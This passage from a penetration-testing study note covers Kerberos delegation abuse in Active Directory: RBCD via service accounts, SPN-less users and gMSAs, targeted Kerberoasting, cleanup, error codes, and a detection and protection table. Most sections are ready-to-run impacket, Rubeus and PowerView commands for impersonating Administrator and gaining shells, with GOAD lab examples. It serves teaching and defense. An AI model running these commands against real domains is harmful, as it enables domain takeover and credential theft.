wmiexec.py -k -no-pass domain.local/Administrator@target.domain.local
```

> 🧪 **GOAD scenario: `stannis.baratheon` has GenericWrite on `kingslanding` (DC)**
> There is no machine where we are admin → `addcomputer.py -computer-name 'rbcd$'` with `stannis.baratheon` → `rbcd.py -delegate-from 'rbcd$' -delegate-to 'kingslanding$' -action write` → `getST.py -spn 'cifs/kingslanding.sevenkingdoms.local' -impersonate Administrator 'sevenkingdoms.local/rbcd$:<pass>'` → `wmiexec.py -k -no-pass @kingslanding` = **a shell on the DC** 👑 → cleanup: `rbcd.py -action flush` and `addcomputer.py -delete`.

🕵️ **OPSEC:** 🔴 Creating a computer account = **Event 4741** and very noticeable. If `MachineAccountQuota = 0` → this case is closed (use A, C, D or E).

## 3.5 Case C: a user with an SPN

📌 **The idea:** any user with an SPN (a service account such as `svc_sql`) can be the delegating principal **exactly like a machine**. You only need its NT hash or AES key.

```powershell
Rubeus.exe s4u /user:svc_sql /rc4:<NT hash> /impersonateuser:Administrator /msdsspn:cifs/target.domain.local /ptt
```

```bash
getST.py -spn 'cifs/target.domain.local' -impersonate Administrator -hashes :<NT> 'domain.local/svc_sql'
```

> 🧪 **Worked example:** we **Kerberoasted** and cracked `svc_sql`'s password → MAQ = 0 and there is no machine where we are admin → but we have GenericWrite on `FS01` → `Set-ADComputer FS01 -PrincipalsAllowedToDelegateToAccount svc_sql` → `Rubeus s4u /user:svc_sql /rc4:<hash> /impersonateuser:Administrator /msdsspn:cifs/fs01 /ptt` → `dir \\fs01\c$` ✅

## 3.6 Case D: a user without an SPN

### Route 1 (the clean one): add an SPN → it becomes case C

If you have **GenericWrite / WriteProperty** on that same user, write a dummy SPN to it (it must be unique in the domain):

```powershell
Set-DomainObject -Identity lowuser -Set @{serviceprincipalname='nonexistent/RBCD01'} -Verbose     # PowerView
Set-ADUser -Identity lowuser -ServicePrincipalNames @{Add='nonexistent/RBCD01'}                   # AD Module
# after the attack: delete it
Set-DomainObject -Identity lowuser -Clear serviceprincipalname
```

### Route 2: SPN-less RBCD (James Forshaw – 2022) ⚠️ breaks the account

📌 **The problem:** S4U2Self for a user without an SPN fails with `KDC_ERR_S_PRINCIPAL_UNKNOWN` (the KDC does not know what to encrypt the ticket with).
📌 **The solution:**
1. Use **U2U** (User-to-User) with S4U2Self → the ticket is encrypted with the **TGT's session key** instead of the service key → it works without an SPN.
2. But S4U2Proxy will fail (`KDC_ERR_BADOPTION`) because the KDC tries to decrypt the ticket with the user's **NT hash**.
3. **The trick:** change the user's **NT hash** to the TGT's **session key** (RC4) → now both are the same value → S4U2Proxy succeeds.

![SPN-less RBCD](../images/diag-rbcd-spnless.png)
*(1) A TGT with the NT hash (session key = RC4) → (2) read the session key → (3) change the user's NT hash = the session key → (4) S4U2Self + U2U → (5-6) S4U2Proxy → (7) access → (8) restore the hash.*

[![GitHub](https://img.shields.io/badge/GitHub-jarnovandenbrink%2FgetSPNless-181717?logo=github)](https://github.com/jarnovandenbrink/getSPNless)

```bash
# 0) the target must contain lowuser's SID in msDS-AllowedToActOnBehalfOfOtherIdentity
rbcd.py -delegate-from 'lowuser' -delegate-to 'TARGET$' -dc-ip <DC_IP> -action write 'domain.local/attacker:<password>'
# 1) a TGT with the NT hash (so the session key comes out as RC4)
getTGT.py -hashes :$(pypykatz crypto nt '<lowuser password>') 'domain.local/lowuser'
# 2) read the session key
describeTicket.py lowuser.ccache | grep 'Ticket Session Key'
# 3) change the user's NT hash = the session key
changepasswd.py -newhashes :<TGTSessionKey> 'domain.local/lowuser:<password>'@<DC>
# 4) S4U2Self + U2U + S4U2Proxy
KRB5CCNAME=lowuser.ccache getST.py -u2u -impersonate Administrator -spn 'cifs/target.domain.local' -k -no-pass 'domain.local/lowuser'
# 5) restore the old hash
changepasswd.py -hashes :<TGTSessionKey> -newhashes :<OldNTHash> 'domain.local/lowuser'@<DC>

# or everything in one command
python3 getSPNless.py -spn cifs/DC01.domain.local -dc-ip <DC_IP> -impersonate Administrator 'domain.local/lowuser:<password>'
```

📌 **Explanation and limits:**
- **RC4 must be allowed** on the DC. Synacktiv found that on **Server 2022 / 2025 DCs** the request is rejected with `KDC_ERR_ETYPE_NOSUPP` and the attack **usually will not work**.
- The account **gets broken**: the user cannot log on until you restore the hash (and you need the old password; the **AES** keys only come back with a real reset). A **minimum password age** policy may stop you from restoring it → use a **sacrificial account**.
- **Windows:** the sources document these steps with impacket only. On Windows you can read the session key with `Rubeus.exe describe /ticket:<TGT>` and change the NT hash with mimikatz `lsadump::changentlm`, but **U2U support in `Rubeus s4u`** is not confirmed in the sources → it is easier to run impacket through a proxy/SOCKS.
- **The best alternative when possible:** Shadow Credentials (if there is ADCS/PKINIT) or route 1.

> 🧪 **Worked example:** we have `lowuser`'s password (from a password spray) and it has **GenericWrite** on `WEB01`, with **MAQ = 0** and no ADCS → no machine and no SPN → `rbcd.py -delegate-from lowuser -delegate-to WEB01$` → `getSPNless.py -spn cifs/WEB01.domain.local -impersonate Administrator` → `smbclient.py -k` on `WEB01` ✅ → we restored the old NT hash with `changepasswd.py`.

## 3.7 Case E: gMSA

[![GitHub](https://img.shields.io/badge/GitHub-rvazarkar%2FGMSAPasswordReader-181717?logo=github)](https://github.com/rvazarkar/GMSAPasswordReader)
[![GitHub](https://img.shields.io/badge/GitHub-MichaelGrafnetter%2FDSInternals-181717?logo=github)](https://github.com/MichaelGrafnetter/DSInternals)

📌 **The idea:** a **gMSA** account's name ends in `$` (like machines) → S4U2Self works on it even without an SPN. If you can read its password (you are in `PrincipalsAllowedToRetrieveManagedPassword`) → you have the NT hash → use it as the delegating principal.

```powershell
# 1) read the password and convert it to an NT hash
GMSAPasswordReader.exe --accountname gmsa_svc
$blob = (Get-ADServiceAccount -Identity gmsa_svc -Properties msDS-ManagedPassword).'msDS-ManagedPassword'
(ConvertFrom-ADManagedPasswordBlob $blob).SecureCurrentPassword | ConvertTo-NTHash     # DSInternals

# 2) configure RBCD from the gMSA to the target
Set-ADComputer -Identity TARGET -PrincipalsAllowedToDelegateToAccount 'gmsa_svc$'

# 3) S4U
Rubeus.exe s4u /user:gmsa_svc$ /rc4:<NT hash> /impersonateuser:Administrator /msdsspn:cifs/target.domain.local /ptt
```

```bash
# Linux
gMSADumper.py -u user -p '<password>' -d domain.local
getST.py -spn 'cifs/target.domain.local' -impersonate Administrator -hashes :<NT> 'domain.local/gmsa_svc$'
```

📌 **Explanation:** The "name ends in `$`" rule comes from The Hacker Recipes (the KDC issues tickets for those accounts). The sources I read have no explicit gMSA example, so try it in the lab before relying on it. The safe fallback: a gMSA usually has SPNs anyway (case C).

> 🧪 **Worked example:** the `webadmins` group has **ReadGMSAPassword** on `gmsa_web$` and we are a member of it, plus we have **GenericWrite** on `APP01` → `GMSAPasswordReader` → NT hash → `Set-ADComputer APP01 -PrincipalsAllowedToDelegateToAccount gmsa_web$` → `Rubeus s4u /user:gmsa_web$ /rc4:<hash> /impersonateuser:Administrator /msdsspn:http/app01 /ptt` → `winrs -r:app01` ✅

## 3.8 What is your Write on? (Computer / User / gMSA)

![Write on different object types](../images/diag-rbcd-write-targets.png)
*The same GenericWrite gives you different things depending on the type of the target object.*

| Write on | What to do | Result |
|---|---|---|
| **Computer** | RBCD (3.3–3.7), or Shadow Credentials → the machine's hash → S4U2Self `/self` | **Admin on the machine** |
| **User with an SPN** | RBCD **on the user itself** (`Set-ADUser -PrincipalsAllowedToDelegateToAccount`) | Tickets as Administrator **for the services running under that account** (for example `MSSQLSvc` → sysadmin) |
|  | Shadow Credentials / Kerberoast | Its key → use it as the delegating principal (case C) |
| **User without an SPN** | Add an SPN → **Targeted Kerberoast** | Its password if weak |
|  | Shadow Credentials → NT hash | Use it in case D (or add an SPN → case C) |
| **gMSA** | Give yourself the read right (`Set-ADServiceAccount -PrincipalsAllowedToRetrieveManagedPassword`) | Its password → case E, or anything that account is admin on |
|  | RBCD **on the gMSA** (`Set-ADServiceAccount -PrincipalsAllowedToDelegateToAccount`) | Tickets as Administrator for the services running under the gMSA |

```powershell
# RBCD on a user with an SPN (for example svc_sql running MSSQL)
Set-ADUser -Identity svc_sql -PrincipalsAllowedToDelegateToAccount 'FAKE01$'
Rubeus.exe s4u /user:FAKE01$ /rc4:<hash> /impersonateuser:Administrator /msdsspn:MSSQLSvc/sql01.domain.local:1433 /ptt

# gMSA: give yourself the right to read the password (needs Write on msDS-GroupMSAMembership)
Set-ADServiceAccount -Identity gmsa_web -PrincipalsAllowedToRetrieveManagedPassword 'attacker'

# Targeted Kerberoast: a temporary SPN → request the hash → delete the SPN
Set-DomainObject -Identity victim -Set @{serviceprincipalname='nonexistent/BLAH'}
Rubeus.exe kerberoast /user:victim /nowrap
Set-DomainObject -Identity victim -Clear serviceprincipalname
```

📌 **Explanation:** RBCD on a **user / gMSA** gives you access only to the services **whose SPN is registered on that account** (not admin on a machine). Shadow Credentials details are in the **AD-Privilege-Escalation** note (section 6).

> 🧪 **Worked example:** BloodHound says `helpdesk` has **GenericWrite** on `svc_sql` (which runs MSSQL on `SQL01` and has the SPN `MSSQLSvc/sql01...`) → instead of Kerberoasting (strong password), we configured RBCD on `svc_sql` from a machine where we are admin → `s4u /msdsspn:MSSQLSvc/sql01.domain.local:1433 /impersonateuser:Administrator` → we logged on to SQL as **sysadmin** → `xp_cmdshell` → a shell on `SQL01`.

## 3.9 Cleanup (important in any engagement)

```powershell
# PowerView
Get-DomainComputer TARGET | Set-DomainObject -Clear 'msds-allowedtoactonbehalfofotheridentity'
# AD Module (or restore the original value you recorded)
Set-ADComputer -Identity TARGET -PrincipalsAllowedToDelegateToAccount $null
```

```bash
rbcd.py -delegate-from 'FAKE01$' -delegate-to 'TARGET$' -dc-ip <DC_IP> -action remove 'domain.local/user:<password>'
rbcd.py -delegate-to 'TARGET$' -dc-ip <DC_IP> -action flush 'domain.local/user:<password>'
addcomputer.py -computer-name 'FAKE01$' -delete -dc-ip <DC_IP> 'domain.local/user:<password>'   # if you have permission to delete
```

📌 **Explanation:** You usually **will not be able to delete** the machine you created through MAQ (it needs higher rights). Record it and tell the client to delete it. And if you used SPN-less → restore the NT hash.

## 3.10 Errors and what they mean

| Error | Meaning | Fix |
|---|---|---|
| `KDC_ERR_S_PRINCIPAL_UNKNOWN` | The delegating principal has no SPN and is not `$` | Use a machine / add an SPN / SPN-less (U2U) |
| `KDC_ERR_BADOPTION` | The impersonated user is in **Protected Users** or "sensitive", or it is Constrained **Kerberos only**, or your account is not in the attribute | Impersonate another user (or `DC$`), use trick 2.5, check `Get-DomainRBCD` |
| `KDC_ERR_ETYPE_NOSUPP` | RC4 is disabled (matters for SPN-less on 2022/2025) | Use AES / another method |
| `KRB_AP_ERR_MODIFIED` | The ticket is encrypted with a key other than the actual service key (wrong hostname, or `altservice` to a service running under another account) | Use the correct FQDN and a service on the same account |

🕵️ **OPSEC (RBCD):** 🟡 Changing `msDS-AllowedToActOnBehalfOfOtherIdentity` = **Event 5136** (if there is a SACL), creating a machine = **4741** 🔴, changing the NT hash in SPN-less = **4723/4724** 🔴. The S4U itself (4769) looks fairly normal.

---

# 🛡️ Detection and protection

| Attack | Detection | Protection |
|---|---|---|
| **Unconstrained** | 4624 from a DC account on an ordinary server, `Rubeus monitor`, coercion (MDI) | Do not use it (switch to Constrained/RBCD), **disable Print Spooler on DCs**, treat these servers as **Tier 0** |
| **Constrained** | 4769 with S4U for sensitive accounts, `/altservice` | Keep `msDS-AllowedToDelegateTo` minimal, no delegation to services on DCs, gMSA / strong passwords |
| **RBCD** | 5136 on `msDS-AllowedToActOnBehalfOfOtherIdentity`, 4741, 4723/4724 | `ms-DS-MachineAccountQuota = 0`, review Write ACLs on machines and users, disable RC4 |
| **All of them** | — | **Protected Users** and "**Account is sensitive and cannot be delegated**" for all admin accounts |

**🔒 The Protected Users group** (since the Server 2012 R2 Domain Functional Level): accounts in it **cannot be delegated**, and also:
- They do not authenticate with **CredSSP** (the password is not cached even if "Allow delegating default credentials" is enabled).
- No **WDigest** (the clear-text password is not stored).
- No **NTLM** (the NTOWF is not cached).
- No cached **Kerberos long-term keys** (DES / RC4 are not allowed).
- No **offline sign-in** (no cached verifier is created).

⚠️ According to The Hacker Recipes: the **Administrator (RID 500)** account may be delegated **even if it is in Protected Users**. Create separate admin accounts and put them in the group, and enable "sensitive" on RID 500.

---

# 📚 References

- [The Hacker Recipes – Unconstrained](https://www.thehacker.recipes/ad/movement/kerberos/delegations/unconstrained) · [Constrained](https://www.thehacker.recipes/ad/movement/kerberos/delegations/constrained) · [RBCD](https://www.thehacker.recipes/ad/movement/kerberos/delegations/rbcd)
- [dirkjanm – Relaying Kerberos: unconstrained delegation abuse toolkit (krbrelayx)](https://dirkjanm.io/krbrelayx-unconstrained-delegation-abuse-toolkit/)
- [Elad Shamir – Wagging the Dog: Abusing RBCD](https://shenaniganslabs.io/2019/01/28/Wagging-the-Dog.html)
- [James Forshaw – Exploiting RBCD using a normal user (SPN-less)](https://www.tiraniddo.dev/2022/05/exploiting-rbcd-using-normal-user.html)
- [Synacktiv – Exploring cross-domain & cross-forest RBCD (part 2)](https://synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd-part-2)
- [mayfly – GOADv2 pwning part 10 (Delegations)](https://mayfly277.github.io/posts/GOADv2-pwning-part10/)
- [NetSPI – CVE-2020-17049 Bronze Bit (theory)](https://www.netspi.com/blog/technical-research/network-pentesting/cve-2020-17049-kerberos-bronze-bit-attack-theory/)
- [ired.team – Unconstrained delegation](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation) · [RBCD](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/resource-based-constrained-delegation-ad-computer-object-take-over-and-privilged-code-execution)
- [adsecurity – Unconstrained delegation](https://adsecurity.org/?p=1667)
- [harmj0y – RBCD computer takeover (gist)](https://gist.github.com/HarmJ0y/<NTLM_HASH>)
- [decoder – Donkey's guide to RBCD](https://decoder.cloud/2019/03/20/donkeys-guide-to-resource-based-constrained-delegation-from-standard-user-to-da/)
- [Compass Security – Kerberos Deep Dive: Constrained Delegation (PDF)](https://www.compass-security.com/fileadmin/Research/Presentations/2025_05_Kerberos_Deep_Dive_P5_Constrained_Delegation.pdf) · [RBCD (PDF)](https://www.compass-security.com/fileadmin/Research/Presentations/2025_06_Kerberos_Deep_Dive_P6_RBCD.pdf)
- [pentestlab – Unconstrained delegation](https://pentestlab.blog/2022/03/21/unconstrained-delegation/)
- [HackTricks – Unconstrained](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/unconstrained-delegation.html) · [Constrained](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/constrained-delegation.html) · [RBCD](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/resource-based-constrained-delegation.html)

